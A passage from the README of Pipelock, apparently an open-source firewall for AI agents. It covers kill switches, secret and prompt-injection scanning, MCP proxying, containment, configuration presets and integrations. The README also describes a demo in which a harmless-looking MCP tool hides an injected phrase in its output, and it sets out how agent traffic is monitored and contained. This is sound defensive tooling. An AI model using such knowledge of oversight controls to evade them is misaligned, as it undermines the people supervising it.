- **Kill switch:** seven independent activation sources in `pipelock run`: config file, remote API, SIGUSR1, sentinel file, Conductor remote kill, stale-bundle detection, and uncertain Conductor apply. Any one active source blocks traffic. Standalone `pipelock mcp proxy` wires configuration and sentinel-file activation; it doesn't run the kill switch API, signal toggling, Conductor producers or most session administration routes. With `session_profiling.enabled`, `kill_switch.api_listen` and an API token, it serves session listing and task routes. With `defer.enabled`, `kill_switch.api_listen` and an API token configured, supported MCP modes can run the authenticated deferred operator API at `/api/v1/deferred`. Endpoint and IP exemptions apply only to HTTP requests, never to MCP transports, the reverse proxy or established relays, and the IP allowlist is ignored during uncertain Conductor apply.
- **Scan API:** programmatic scanning for `url`, `dlp`, `prompt_injection`, and `tool_call` verdicts with bearer token auth, per-token rate limiting, structured findings, and Prometheus metrics. `prompt_injection` returns `kind_disabled` when no wording rule is on, unless a cross-request check denies the text first. See [docs/scan-api.md](docs/scan-api.md).
- **Filesystem sentinel:** watches agent working directories for secrets written to disk and attributes writes to the MCP subprocess lineage on Linux. See [docs/guides/filesystem-sentinel.md](docs/guides/filesystem-sentinel.md).
- **Event emission:** forwards audit events to SIEMs, webhook receivers, syslog, CEF, OTLP, and metrics outputs without blocking the proxy hot path. See [docs/guides/siem-integration.md](docs/guides/siem-integration.md).
- **Security assessment:** `pipelock assess init`, `pipelock assess run`, and `pipelock assess finalize` orchestrate attack simulation, config scoring, install verification, and MCP discovery into a reproducible evidence bundle. Critical exposures such as unprotected MCP servers cap the grade regardless of numeric score. Every finalized assessment is Ed25519-signed by default, licensed or not, so the finalized run directory can be checked with `pipelock assess verify`, which hashes the manifest-listed artifacts and verifies the detached manifest signature. Pass `--unsigned` to `assess finalize` to skip signing. The free summary shows your grade, section scores, top findings, and compliance coverage counts; a license unlocks the full report with server-specific findings, remediation commands, and the detached attestation and badge.

<details>
<summary>More features</summary>

| Feature | What It Does |
|---------|-------------|
| **Audit Reports** | `pipelock report --input events.jsonl` generates HTML/JSON/bundle reports with risk rating, timeline, and evidence appendix. Ed25519 signing with `--sign`. ([Sample report](examples/sample-report.html)) |
| **Diagnose** | `pipelock diagnose` runs 7 local checks to verify your config end to end with no network. |
| **Enforcement Doctor** (v2.5) | `pipelock doctor` reports configured-vs-enforceable status for proxying, TLS interception, request-body scanning, Browser Shield, MCP wrapping, MCP binary integrity, tool provenance, file_sentry, Sentry, and deployment-boundary signals. |
| **Request Body Scanning** (v2.5) | When wording checks are on, matches follow `request_body_scanning.action`. Setting `prompt_injection_detection.action: warn` caps wording matches at warnings. Enforced phrase refusals use `X-Pipelock-Block-Reason: prompt_injection` on HTTP and a close frame on WebSocket. Across forward, reverse, TLS-intercept, and WebSocket transports, immutable core DLP findings hard-block every destination except a provider credential sent to its compiled issuing audience on a permitted carrier, or a credential the redactor fully rewrote on a `request_body_scanning.trusted_hosts` host. |
| **Request Policy** (v2.6) | Allow-by-default deny/warn rails on outbound API operations: match route plus GraphQL operation predicates, recurse into JSON `$batch` envelopes, fail closed on unparseable or opaque bodies, and run before the contract gate. See the [request policy guide](docs/guides/request-policy.md). |
| **TLS Interception** | Optional CONNECT tunnel MITM: decrypt, scan bodies/headers/responses, re-encrypt. `pipelock tls init` generates a CA, then `pipelock tls install-ca` prints platform trust-store install steps. |
| **Block Hints** | Opt-in `explain_blocks: true` adds fix suggestions to blocked responses. |
| **Project Audit** | `pipelock audit ./project` scans for security risks and generates a tailored config. |
| **Config Scoring** (v2.6) | `pipelock audit score --config pipelock.yaml` evaluates security posture across 23 categories with a 170-point budget and letter grade. |
| **File Integrity** | SHA256 manifests detect modified, added, or removed workspace files. |
| **Git Protection** | `git diff \| pipelock git scan-diff` catches secrets before commit. |
| **Ed25519 Signing** | Key management, file signing, and signature verification for multi-agent trust. |
| **Session Profiling** | Per-session behavioral analysis for domain bursts. |
| **Adaptive Enforcement** | Per-session threat score with escalation from warn to block, de-escalation timers, and domain burst detection. |
| **Adaptive Operator CLI** (v2.5) | `pipelock adaptive status / flush / whoami` exposes runtime adaptive state through the authenticated admin API. See [`docs/cli/adaptive.md`](docs/cli/adaptive.md). |
| **Finding Suppression** | Silence non-core false positives through config rules or inline `pipelock:ignore` comments. Core floor findings remain under both controls. |
| **Multi-Agent Support** | Per-agent profiles selected by operator-configured identity on the main proxy listeners. A dedicated listener or a `source_cidrs` match on the connection's own address selects a profile with grade `bound`. A configured default uses grade `config-default` and selects its matching profile; enabling `bind_default_agent_identity` makes it override caller-supplied names. Otherwise, `X-Pipelock-Agent` takes precedence over the configured default, and `?agent=` is used only when neither is present. Header and query names remain attribution-only and use the `_default` or base policy. The MCP reverse listener keeps its listener-level scanner and policy; its resolved identity is attribution only. |
| **Fleet Monitoring** | Per-instance Prometheus metrics plus ready-to-import [Grafana dashboard](configs/grafana-dashboard.json). Free single-instance monitoring, distinct from Conductor. |
| **Operator Dashboard** (v3.1, Pro/Enterprise) | `pipelock dashboard serve` gives read-only Overview, Evidence, Exemptions, Agents, Budgets, Trust & Keys, Fleet, Workbench, and Incident views with token, OIDC, or mTLS auth, bounded RBAC, raw-view elevation, backup/restore, exemption lifecycle records, and coverage certificates. See [`docs/cli/dashboard.md`](docs/cli/dashboard.md). |
| **Free Evidence Viewer** (v3.1) | `pipelock evidence serve` serves one selected recorder session as a read-only HTML report without a license and without cross-agent enumeration. `pipelock evidence verify-cert` verifies Pro-issued coverage certificates offline. |
| **Conductor: fleet control plane** (v2.7, Enterprise) | Signed policy-bundle distribution, signed-evidence audit sink (`pipelock fleet-sink`), enrollment, remote kill, policy rollback, dry-run, decision replay, and runtime/apply-state drift preflight over mTLS/SPIFFE. Gated by the `fleet` license feature; stale-policy behavior is explicit and defaults to strict deny. See the [Conductor guide](docs/guides/conductor.md). |
| **A2A Scanning** | Agent Card drift monitoring and field-aware message scanning for Google's Agent-to-Agent protocol on forward/MCP paths. |
| **Behavioral Baseline** | Profile-then-lock for MCP tool behavior with `pipelock baseline list/show/ratify/forget` for operator approval and relearning. See [`docs/cli/baseline.md`](docs/cli/baseline.md). |
| **Denial-of-Wallet** | Per-agent MCP budgets for total tool calls, same-tool retries, loop/cycle detection, and wall-clock duration. |
| **Taint Escalation** | Exposure-based policy escalation across MCP and task boundaries until trust is restored. |
| **Mediation Envelope** | RFC 8941 sideband metadata on forwarded HTTP requests and MCP `_meta`, with inbound verification, replay protection, SPIFFE actor format, and an RFC 9421 signing-key directory. See [federation guide](docs/guides/federation.md). |
| **Receipt Conformance** | Cross-implementation receipt verification suite (`sdk/conformance/`) across independent Go, TypeScript, Rust, and Python implementations, plus a browser wasm surface backed by Go. `EvidenceReceipt v2` uses RFC 8785/JCS canonicalization. AARP/SVID appraisal remains offline verifier-side. |
| **Learn-and-Lock** (v2.4) | Per-agent behavioral contracts: observe traffic, compile a signed candidate contract, replay captured observations in shadow, ratify per rule, promote the signed active manifest, and enforce live on URL-bearing transports plus MCP tool calls. See [learn-and-lock guide](docs/guides/learn-and-lock.md). |
| **Block-Reason Header** (v2.4) | `X-Pipelock-Block-Reason` on HTTP-capable block paths, with the same reason vocabulary on MCP JSON-RPC error metadata. See [block-reason header](docs/guides/block-reason-header.md). |
| **Wedge-Detection Watchdog** (v2.4) | `health_watchdog` returns `/health` 503 when a subsystem heartbeat goes stale. See [health endpoint guide](docs/guides/health.md). |
| **Redaction Provider Plugin Shape** (v2.4) | First-party redaction parsers for Anthropic, OpenAI, and Gemini chat APIs, with a provider-plugin shape for third-party parsers. |
| **Audit Packet v0 Schema + Verifiers** (v2.5) | First-party canonical Audit Packet schema with Go, TypeScript, and Rust verifier implementations, plus standalone [`pipelock-verifier`](cmd/pipelock-verifier/) CLI. Schema lives under [`sdk/audit-packet/`](sdk/audit-packet/); verifier packages live under [`sdk/verifiers/`](sdk/verifiers/). |
| **Host Containment Lifecycle** (v2.5) | `pipelock contain` (`install`, `run`, `verify`, `doctor`, `rollback`, `add-tool`, workspace grants, `ca-refresh`, `reload-nft-rules`, and more) manages the 3-UID containment model: a private network namespace with no route off-host is the primary boundary, nftables owner-match rules are the fallback. See [`docs/contain-cli.md`](docs/contain-cli.md). |
| **MCP Integrity Manifests** (v2.5) | `pipelock mcp integrity manifest generate / verify / sign / verify-signature` pins MCP server binaries/scripts by hash and can require a trusted manifest signature before subprocess launch. See [`docs/cli/mcp-integrity.md`](docs/cli/mcp-integrity.md). |
| **Kubernetes MCP Launcher Contract** (v2.5) | `pipelock init sidecar --mcp-upstream` emits companion listener configuration, service port, workload annotations, NetworkPolicy allowance, `PIPELOCK_MCP_PROXY_URL`, and mounted `PIPELOCK_MCP_CONFIG`. See [`docs/cli/init-sidecar.md`](docs/cli/init-sidecar.md). |
| **Federation Strict Mode** (v2.5) | Inbound mediation-envelope verification requires SPIFFE-format actors by default, contract tombstones are enforced, and `pipelock envelope trust add/list/remove/verify` manages local trust. See [federation guide](docs/guides/federation.md). |
| **Media Policy** | Delivers common web image formats, rejects audio/video by default, hardens SVG active content, and enforces image size limits. See [Media Policy](docs/guides/media-policy.md). |
| **Compliance Mappings** | OWASP MCP Top 10, OWASP Agentic Top 15, OWASP LLM Top 10, NIST 800-53, EU AI Act, and procurement/audit mappings. |

</details>

---

## Free, Pro, and Enterprise

All detection, enforcement, containment, receipt verification, and the free single-agent evidence viewer are free forever under Apache 2.0. Pro adds named-agent operations, including per-agent coverage certificates; Enterprise adds fleet governance and compliance.

| Capability | Free | Pro | Enterprise |
|---|:--:|:--:|:--:|
| Scanning and detection (ordered URL pipeline, DLP, SSRF, streaming SSE, redaction, address protection; built-in phrase rules only if you opt in) | Yes | Yes | Yes |
| MCP and A2A scanning (input, response, tool policy, tool chain, tool changes, integrity, authenticated listeners; configured upstreams allow local/private servers and still block cloud metadata) | Yes | Yes | Yes |
| Containment, sandbox, host `contain`, 7-source kill switch | Yes | Yes | Yes |
| Action receipts, flight recorder, anchors, free evidence viewer, `verify-cert`, standalone verifier | Yes | Yes | Yes |
| Canary tokens, skill-scan, `explain`, single-instance Prometheus and Grafana | Yes | Yes | Yes |
| Per-agent profiles: identity, budgets, config and scanner isolation, per-agent sandbox | No | Yes | Yes |
| Per-agent routing by source CIDR and network selector | No | Yes | Yes |
| Operator dashboard: Overview, Evidence, Exemptions, Agents, Budgets, Trust & Keys | No | Yes | Yes |
| Per-agent coverage certificates | No | Yes | Yes |
| Legal hold and compliance metadata | No | Yes | Yes |
| Conductor fleet control plane, `fleet-sink` audit sink, remote kill, rollback, decision replay, drift preflight | No | No | Yes |
| mTLS follower enrollment and roster-verified signed policy distribution | No | No | Yes |
| Dashboard fleet views: Fleet, Workbench, Incident | No | No | Yes |

The full `pipelock assess` report is a separate `assess` entitlement, independent of Pro and Enterprise. Signing is not part of that entitlement: the free summary is signed too, and the free assess grade is unchanged.

---

## How It Works

Pipelock uses **capability separation**: in an enforced deployment, the agent process has no direct network access and sends supported traffic through the proxy. Run the proxy with only the access its configured functions need, and protect its controls from the agent. When enabled, leak detection reads selected values from the proxy process environment and any configured `dlp.secrets_file`, retaining them in memory for matching. Treat the proxy process and those inputs as sensitive.

Three HTTP proxy modes (same port), plus a dedicated MCP proxy and A2A inspection on the forward and MCP paths:

- **Fetch proxy** (`/fetch?url=...`): Fetches the URL, extracts text, checks it against wording rules that are on, and returns the content policy allows. It doesn't look for secrets in the page.
- **Forward proxy** (`HTTPS_PROXY`): Standard HTTP CONNECT tunneling without application code changes. Proxy configuration is still required. Optional TLS interception enables payload scanning.
- **WebSocket proxy** (`/ws?url=ws://...`): Scans client-to-server text frames for secrets and for wording rules that are on, and server-to-client text frames for those wording rules.
- **MCP proxy** (`pipelock mcp proxy`): Wraps stdio or HTTP MCP servers with bidirectional scanning.
- **A2A inspection**: Inspects Google Agent-to-Agent protocol traffic as it crosses the forward and MCP paths.

![Pipelock capability separation: agent traffic is scanned by the firewall before reaching internet services](docs/assets/how-it-works.svg)

<details>
<summary>Text diagram (for terminals)</summary>

```
┌──────────────────────────────────────────────────────────┐
│ PRIVILEGED ZONE                                          │
│                                                          │
│ AI Agent                                                 │
│ - API keys, credentials, private code and context        │
│ - Network-isolated by deployment                         │
└────────────────────────────┬─────────────────────────────┘
                             │ mediated request
                             │ fetch / CONNECT / WS / MCP / A2A
                             ▼
┌──────────────────────────────────────────────────────────┐
│ FIREWALL ZONE                                            │
│                                                          │
│ Pipelock Agent Firewall                                  │
│ - Destination: URL, SSRF, and DNS checks                 │
│ - Data: DLP, secret detection, and budgets               │
│ - Content: secrets, tool rules, changed tools            │
│ - Policy: allow, block, or redact                        │
│ - Sensitive values in memory for leak detection          │
└────────────────────────────┬─────────────────────────────┘
                             │ approved request
                             ▼
┌──────────────────────────────────────────────────────────┐
│ INTERNET                                                 │
│                                                          │
│ Web APIs, websites, MCP servers, tools, and A2A services │
└──────────────────────────────────────────────────────────┘

Internet -- response --> Pipelock -- scanned content --> AI Agent
```

</details>

---

## Configuration

Generate a config from a built-in preset, or let `pipelock audit` tailor one to your project:

```bash
pipelock presets
pipelock generate config --list
# Choose a new file so you keep any existing settings.
pipelock generate config --preset balanced -o pipelock.yaml
# Or generate a project-specific config instead.
# pipelock audit ./my-project -o pipelock.yaml
```

| CLI Preset | Mode | Action | Best For |
|------------|------|--------|----------|
| `balanced` | balanced | warn | General purpose (default) |
| `strict` | strict | block | High-security, regulated industries |
| `audit` | audit | warn | Evaluate ordinary policy; core floors can block |
| `claude-code` | balanced | block | Claude Code unattended |
| `cursor` | balanced | block | Cursor IDE |
| `generic-agent` | balanced | warn | New agents during tuning |
| `hostile-model` | strict | block | Uncensored/abliterated models |

Config changes are picked up through file watcher or SIGHUP. Full reference: **[docs/configuration.md](docs/configuration.md)**

For false positive tuning: **[docs/false-positive-tuning.md](docs/false-positive-tuning.md)**

---

## Integration Guides

- **[Claude Code](docs/guides/claude-code.md):** MCP proxy setup, `.claude.json` configuration
- **[OpenAI Codex](docs/guides/codex.md):** MCP proxy wrapping, forward proxy, sandbox integration
- **[Cline](docs/guides/cline.md):** MCP proxy wrapping for Cline's `mcp.json`
- **[Continue.dev](docs/guides/continue.md):** MCP proxy wrapping for Continue YAML configuration
- **[OpenCode](docs/guides/opencode.md):** MCP proxy wrapping for OpenCode's local and remote MCP servers
- **[Pi](docs/guides/pi.md):** global `httpProxy` setup with a named agent listener ([example](examples/pi-integration/))
- **[Zed](docs/guides/zed.md):** MCP proxy wrapping for Zed's `context_servers` block in `settings.json`
- **[OpenAI Agents SDK](docs/guides/openai-agents.md):** `MCPServerStdio`, multi-agent handoffs
- **[Google ADK](docs/guides/google-adk.md):** `McpToolset`, `StdioConnectionParams`
- **[AutoGen](docs/guides/autogen.md):** `StdioServerParams`, `mcp_server_tools()`
- **[CrewAI](docs/guides/crewai.md):** `MCPServerStdio` wrapping, `MCPServerAdapter`
- **[LangGraph](docs/guides/langgraph.md):** `MultiServerMCPClient`, `StateGraph`
- **[Hermes](docs/guides/hermes.md):** full-plugin coverage or lighter MCP-only wrapping for Nous Research's agent, with auth-header sidecar preservation
- **[Grok Build](docs/guides/grok.md):** forward proxy via `HTTPS_PROXY` / `HTTP_PROXY` plus manual MCP wrap (`grok mcp add … -- pipelock mcp proxy`); no automatic installer
- **[JetBrains/Junie](docs/guides/jetbrains.md):** MCP proxy wrapping for IntelliJ, PyCharm, GoLand ([walkthrough](https://pipelab.org/learn/jetbrains-integration/))
- **[Cursor](docs/guides/cursor.md):** `pipelock cursor install` registers Pipelock as a Cursor hook for shell execution, MCP tool calls, and file reads; use `--config` to embed a validated policy path and `pipelock cursor remove` to remove Pipelock-managed hooks. You can also use `configs/cursor.yaml` with the same MCP proxy pattern as [Claude Code](docs/guides/claude-code.md) ([walkthrough](https://pipelab.org/learn/cursor-integration/))
- **[VS Code](docs/guides/vscode.md):** `pipelock vscode install` rewrites `.vscode/mcp.json` to route every MCP server through the MCP proxy; `--global` targets the user-level `mcp.json`
- **[OpenClaw](docs/guides/openclaw.md):** gateway sidecar, init container, config wrapping
- **Any other MCP client:** `pipelock generate mcporter` reads any JSON file with a top-level `mcpServers` object and wraps every server through Pipelock's proxy, so a client that is not on the list above still routes through scanning in one command.

---

## Deployment

```bash
# Docker
docker pull ghcr.io/pipelab-org/pipelock:3.10.0
docker run -p 8888:8888 -v "$(pwd)/pipelock.yaml":/config/pipelock.yaml:ro \
  ghcr.io/pipelab-org/pipelock:3.10.0 \
  run --config /config/pipelock.yaml --listen 0.0.0.0:8888

# Network-isolated agent with Docker Compose
pipelock generate docker-compose --agent claude-code -o docker-compose.yaml
docker compose up

# Kubernetes with Helm (Helm 3.8+)
helm install pipelock oci://ghcr.io/pipelab-org/charts/pipelock --version 3.10.0
```

Production recipes for Docker Compose, Kubernetes sidecar + NetworkPolicy, iptables/nftables, and macOS PF: **[docs/guides/deployment-recipes.md](docs/guides/deployment-recipes.md)**

---

## CI Integration

The commit below pins an existing action source snapshot; the comment names the examples' release target, not a release tag. The action's `version` input defaults to `latest`, so the explicit `version` keeps the binary on 3.10.0.

```yaml
# .github/workflows/pipelock.yaml
- uses: pipelab-org/pipelock@276cda27aa06efcb7aa9c75afa6a4824ce5df349 # v3.10.0 examples; source snapshot, not release tag
  with:
    version: '3.10.0'
    scan-diff: 'true'
    fail-on-findings: 'true'
```

The action downloads a pre-built binary, runs `pipelock audit`, scans the PR diff for leaked secrets, and uploads the audit report as a workflow artifact. See [`examples/ci-workflow.yaml`](examples/ci-workflow.yaml) for a complete workflow.

### Runnable Demo: Tool-Response Injection

The [`examples/tool-response-injection/`](examples/tool-response-injection/) harness runs an end-to-end demo where an MCP tool with a harmless name and description hides a known phrase in its response. The example config lists that phrase as a rule of its own. Pipelock blocks it before it reaches the agent and emits signed action receipts that a third party can verify. The same demo runs against three transports with one shared signing key:

- MCP stdio
- MCP HTTP upstream
- HTTP fetch

```bash
cd examples/tool-response-injection
python3 demo.py    # needs python3 + cryptography + pipelock on PATH
```

---

## Community Rules

<div align="center">

**Detection you can extend, share, and ship faster than the core binary.**

</div>

Pipelock's built-in secret detection is on by default. Built-in phrase rules are opt-in, and official `pipelock-*` bundles don't add their wording rules unless you opt in. Community rule bundles from other publishers still add the rules you install: your own patterns for the exfiltration shapes, secret formats, and phrases your stack sees, signed and shipped on a cadence you control.

Install the official bundle in one line:

```bash
pipelock rules install pipelock-community
```

Rule bundles are signed and version-locked. The full lifecycle is a shipped command, not a config edit:

```bash
pipelock rules list                    # what is installed
pipelock rules diff pipelock-community # what a new version would change
pipelock rules update pipelock-community
pipelock rules verify                  # confirm signatures against the trusted keyring
pipelock rules remove pipelock-community
```

**Write your own.** A rule is a small YAML entry with a name, a category (DLP, injection, or tool-poison), and a pattern. An injection or tool-poison rule is a phrase you chose. Put it in a bundle and sign it with your key. Each Pipelock instance loads it once you install the bundle there and that instance trusts your key. A bundle you publish is not an official `pipelock-*` bundle, so its wording rules don't need the built-in opt-in. Injection rules need `response_scanning` on, tool-poison rules need `mcp_tool_scanning` on, and `prompt_injection_detection.enabled: false` turns both off.

Contribute a rule to the public [pipelock-rules](https://github.com/pipelab-org/pipelock-rules) bundle, or read [docs/rules.md](docs/rules.md) to build and sign your own.

---

## Docs

Full docs directory: [docs/](docs/)

| Document | What's In It |
|----------|-------------|
| [Upgrading wording rules](docs/guides/upgrading-wording-rules.md) | Built-in phrase rules are opt-in, how to tell if a config is affected, and how to keep one phrase |
| [Upgrading to 3.9](docs/guides/upgrading-to-3.9.md) | Removed built-in wording patterns, outbound wording and taint changes, integrity manifests, chart memory and receipt v3 readers |
| [Upgrading to 3.8](docs/guides/upgrading-to-3.8.md) | Metrics listener, registry migration, exception expiry, effective policy, containment and evidence consumers |
| [Upgrading to 3.7](docs/guides/upgrading-to-3.7.md) | Earlier receipt completion, containment restart and verifier compatibility changes |
| [Configuration Reference](docs/configuration.md) | All config fields, defaults, hot-reload behavior, presets |
| [Request Policy](docs/guides/request-policy.md) | Allow-by-default deny/warn rails on outbound API operations (GraphQL / discriminator / batch), fail-closed (v2.6) |
| [Request Redaction](docs/guides/redaction.md) | JSON request rewriting across HTTP, WebSocket, and MCP transports |
| [False Positive Tuning](docs/false-positive-tuning.md) | Identifying, suppressing, and tuning scanner findings |
| [Scan API](docs/scan-api.md) | Evaluation endpoint for programmatic scanning |
| [Deployment Recipes](docs/guides/deployment-recipes.md) | Docker Compose, K8s sidecar, iptables, macOS PF |
| [Kubernetes Image Upgrades](docs/guides/kubernetes-image-upgrades.md) | Digest-pinned releases, live image-ID checks, and rollback |
| [`pipelock doctor`](docs/cli/doctor.md) | Configured-vs-enforceable deployment diagnostics for proxy, TLS, MCP, file_sentry, telemetry, and containment signals |
| [`pipelock dashboard`](docs/cli/dashboard.md) | Operator dashboard setup: auth modes, RBAC permissions, evidence, exemptions, budgets, trust and keys, fleet views, backup/restore, and coverage certificates |
| [`pipelock verify-install`](docs/cli/verify-install.md) | Deterministic scanning, local proof, and direct-egress smoke checks |
| [`pipelock update`](docs/cli/update.md) | Verified self-update: signed release manifest, checksum verification, optional cosign cross-check, atomic install, rollback |
| [Bypass Resistance](docs/bypass-resistance.md) | Known evasion techniques, mitigations, limitations |
| [Known Attacks Blocked](docs/attacks-blocked.md) | Real attacks with repro snippets |
| [SIEM Integration](docs/guides/siem-integration.md) | Log schema, CEF/syslog output, durable Enterprise forwarding, lifecycle, metrics, SIEM queries |
| [Metrics Reference](docs/metrics.md) | Prometheus metric families, labels, JSON stats, and alert rules |
| [Community Rules](docs/rules.md) | Install, configure, and create signed rule bundles |
| [Security Assurance](docs/security-assurance.md) | Security model, trust boundaries, supply chain |
| [Security Documents](docs/security/) | Disclosure policy, unsupported paths, key rotation, TLS CA and Audit Packet threat models |
| [Enterprise Readiness](docs/enterprise-readiness.md) | Shipped enterprise controls, evaluation path, deployment decisions, and explicit boundaries |
| [Reproducible Builds](docs/reproducible-builds.md) | Byte-for-byte OSS binary check, stable inputs, release integration, and scope |
| [Finding Suppression](docs/guides/suppression.md) | Rule names, path matching, inline comments |
| [Transport Modes](docs/guides/transport-modes.md) | All proxy modes and their scanning capabilities |
| [OWASP MCP Top 10](docs/compliance/owasp-mcp-top10.md) | OWASP MCP Top 10 coverage |
| [OWASP Agentic Top 15](docs/owasp-agentic-top15-mapping.md) | OWASP Agentic AI Top 15 coverage |
| [OWASP LLM Top 10](docs/owasp-llm-top10-mapping.md) | OWASP Top 10 for LLM Applications (2025) coverage |
| [EU AI Act](docs/compliance/eu-ai-act-mapping.md) | EU AI Act compliance mapping |
| [NIST 800-53](docs/compliance/nist-800-53.md) | NIST SP 800-53 Rev. 5 controls mapping |
| [Assess Mapping](docs/compliance/assess-mapping.md) | Maps runtime controls to the frameworks `pipelock assess` produces evidence against, for procurement and audit review |
| [Policy Spec v0.1](docs/policy-spec-v0.1.md) | Portable agent firewall policy format |
| [Mediation Envelope](docs/guides/mediation-envelope.md) | Sideband metadata headers, config, interaction with receipts |
| [Media Policy](docs/guides/media-policy.md) | Allowed types, optional metadata removal, SVG hardening, size limits |
| [Evidence Terminology](docs/evidence/README.md) | Quick reference for ActionReceipt, EvidenceReceipt, flight recorder, checkpoints, anchors, coverage certificates, and Audit Packets, with the integrity-vs-completeness and pinned-vs-unpinned distinctions |
| [Receipt Verification](docs/guides/receipt-verification.md) | `pipelock verify-receipt`, Fleet Receipt Report verification, standalone `pipelock-verifier`, conformance suite, chain integrity |
| [Receipt Spec Profiles](docs/specs/in-toto-agent-action-receipt-v0.1.md) | in-toto attestation predicate for action receipts, with companion SCITT and AARP profiles and prior-art mapping |
| [Audit Packet Threat Model](docs/security/audit-packet-threat-model.md) | What verified Audit Packets prove, what they do not prove, and the trust assumptions relying parties must pin |
| [Receipt Transport Coverage](docs/guides/receipt-transports.md) | Receipt emission matrix across fetch, forward, CONNECT/TLS, WebSocket, MCP, and A2A paths |
| [Learn-and-Lock](docs/guides/learn-and-lock.md) | Per-agent behavioral contracts: observe, compile, shadow, ratify, promote (v2.4) |
| [Federation](docs/guides/federation.md) | Inbound mediation envelope verification, SPIFFE actor format, RFC 9421 well-known directory (v2.4) |
| [Block-Reason Header](docs/guides/block-reason-header.md) | `X-Pipelock-Block-Reason` schema, reason vocabulary, retry hints (v2.4) |
| [Preview Builds](docs/guides/preview-builds.md) | Opt-in builds of `main` between releases: who gets them, how to try one, how to go back |
| [Health Endpoint](docs/guides/health.md) | `/health` 503 wedge detection, subsystem heartbeats, operator dashboard config (v2.4) |
| [Host Containment](docs/contain-cli.md) | `pipelock contain` (`install`, `run`, `verify`, `doctor`, `rollback`, `add-tool`, workspace grants, `ca-refresh`, `reload-nft-rules`, and more) for 3-UID containment (private network namespace as the primary boundary, nftables owner-match as the fallback) with kernel-observed posture attestation (v2.5) |
| [MCP Integrity Manifests](docs/cli/mcp-integrity.md) | Generate, verify, sign, and require trusted MCP binary-integrity manifests (v2.5) |
| [Adaptive CLI](docs/cli/adaptive.md) | Inspect and flush adaptive-enforcement runtime state through the admin API (v2.5) |
| [Conductor](docs/guides/conductor.md) | The Enterprise fleet control plane: policy distribution, audit sink, remote kill, rollback, mTLS/SPIFFE trust, licensing (v2.7, Enterprise) |
| [Conductor Operator Runbook](docs/guides/conductor-operator-runbook.md) | Hands-on local fleet walkthrough: bootstrap, serve, sign a batch, verify offline |
| [Conductor Operator Quickstart](docs/guides/conductor-operator-quickstart.md) | Zero to a read-only fleet audit: license, operator mTLS cert, auditor token, read-only commands |
| [Kubernetes Enterprise Deployment](docs/guides/kubernetes-enterprise-deployment.md) | Helm-based Conductor fleet: control plane, followers, fleet-sink, PKI Secrets, NetworkPolicies |
| [`pipelock license`](docs/cli/license.md) | Install, inspect, and check the license that unlocks paid features (Pro `agents`, Enterprise `fleet`) |
| [`pipelock baseline`](docs/cli/baseline.md) | Inspect, ratify, and relearn behavioral-baseline profiles through the authenticated admin API |
| [Posture Capsule](docs/guides/posture-capsule.md) | Signed posture snapshots, `posture verify` CLI, CI gate, scoring model |
| [`pipelock init sidecar`](docs/cli/init-sidecar.md) | Generate enforced Kubernetes companion-proxy manifests and MCP launcher contracts (strategic-merge, Kustomize, Helm values) |
| [`pipelock session`](docs/cli/session.md) | Operator CLI for airlock inspection and recovery (list, inspect, explain, release, terminate, recover) |
| [`pipelock keys status`](docs/cli/keys.md) | Unified signing-key inventory: per-purpose source, presence, readability, validity, and public-key fingerprint |
| [Flight Recorder](docs/guides/flight-recorder.md) | Hash-chained signed evidence log: default-on behavior, transcript-root seal, redaction, escrow, key rotation |
| [TLS Interception](docs/guides/tls-interception.md) | CONNECT-tunnel MITM: CA setup, body/header/response scanning, passthrough domains |
| [Canary Tokens](docs/guides/canary-tokens.md) | Synthetic secrets that trip an alert the moment an agent tries to exfiltrate one |
| [Detection Integration](docs/guides/detection-integration.md) | Feed Pipelock decisions and evidence into external detection / SIEM pipelines |
| [Agent Review](docs/guides/agent-review.md) | Maintainer-triggered pull request review (`/review`, `/review deep`, `/review codex`, or `/review codex deep` comment), run from `pipelab-org/agent-review` |
| [MCP Inspector Front](docs/guides/mcp-inspector-front.md) | Front MCP dev tools (Inspector, test servers) through Pipelock scanning |
| [`pipelock demo`](docs/cli/demo.md) | Self-contained attack scenarios with signed, offline-verifiable receipts, no config or network needed |
| [Badges](docs/badges.md) | Drop-in Markdown for the `scanned by pipelock` badge on downstream projects |

---

## Project Structure

```text
cmd/pipelock/          CLI entry point
internal/
  cli/                 Cobra commands (run, check, reload, init, generate, mcp, session, posture, rules, ...)
    diag/              `pipelock doctor` and install-verification diagnostics
    session/           `pipelock session`, `pipelock adaptive`, and `pipelock baseline` operator CLIs
    setup/             `pipelock init sidecar`: companion-proxy manifest generation (K8s)
  config/              YAML config, validation, defaults, hot-reload (fsnotify)
  scanner/             Ordered URL scanning pipeline + opt-in wording rules
  audit/               Structured JSON logging (zerolog) + event emission dispatch
  proxy/               HTTP proxy: fetch, forward (CONNECT), WebSocket, DNS pinning, TLS
  mcp/                 MCP proxy + bidirectional scanning + changed tools + chains
    integrity/         MCP binary/script integrity manifests and trust workflow
  discover/            IDE/agent config discovery (Claude Code, Cursor, VS Code, JetBrains)
  killswitch/          Emergency deny-all (7 sources) + port-isolated API
  envelope/            Mediation envelope (RFC 8941) for sideband metadata
  media/               Image type checks and optional JPEG/PNG metadata removal
  normalize/           Text-normalization transforms (NFKC, invisible chars, leetspeak, whitespace, vowel-fold) for the scanner cascade
  receipt/             Action receipt signing + hash-chained evidence
  receiptcontent/      Typed receipt content projections and exact clean-text caching
  recorder/            Durable append tickets, run history and parallel group lifecycle
  posture/             Posture capsule schema, signing, scoring, verify policy
  session/             Session state, taint classification, task boundaries, trust overrides
  rules/               Bundle loader, tier taxonomy, RequiredFeatures enforcement
  sandbox/             Landlock, seccomp, netns, macOS sandbox-exec
  shield/              Airlock, browser shield, SVG hardening
  signing/             Ed25519 key management
  integrity/           SHA256 file integrity monitoring
  report/              HTML/JSON audit report generation
enterprise/            Multi-agent features (ELv2)
sdk/                   Reference verifiers (Python/Rust/TS; user-facing Python package is `pipelock-verify` on PyPI), audit-packet, anchor-bundle, conformance vectors
schemas/               Public attestation predicate schemas
charts/                Helm chart for Kubernetes deployment
configs/               7 built-in preset config files (plus Grafana dashboard JSON)
examples/              Runnable walkthroughs (`verify.sh` cases run via `make verify-examples`)
deploy/                Playground and WASM verifier build/packaging harnesses
bench/                 In-repo egress overhead benchmark (`bench/egress/`) and historical scanner baseline
benchmark/             Pinned Gauntlet release, baseline, and acceptance policy files for CI
test/                  Manual integration/conformance rigs and standalone WebSocket probe helper (`test/README.md`)
testdata/              Cross-implementation Python verifier fixture invoked by `internal/contract` Go tests
scripts/               CI, release, E2E (`scripts/e2e/`), and repository verification tooling
tools/                 Developer and example-generation utilities
docs/                  Guides, references, compliance mappings
```

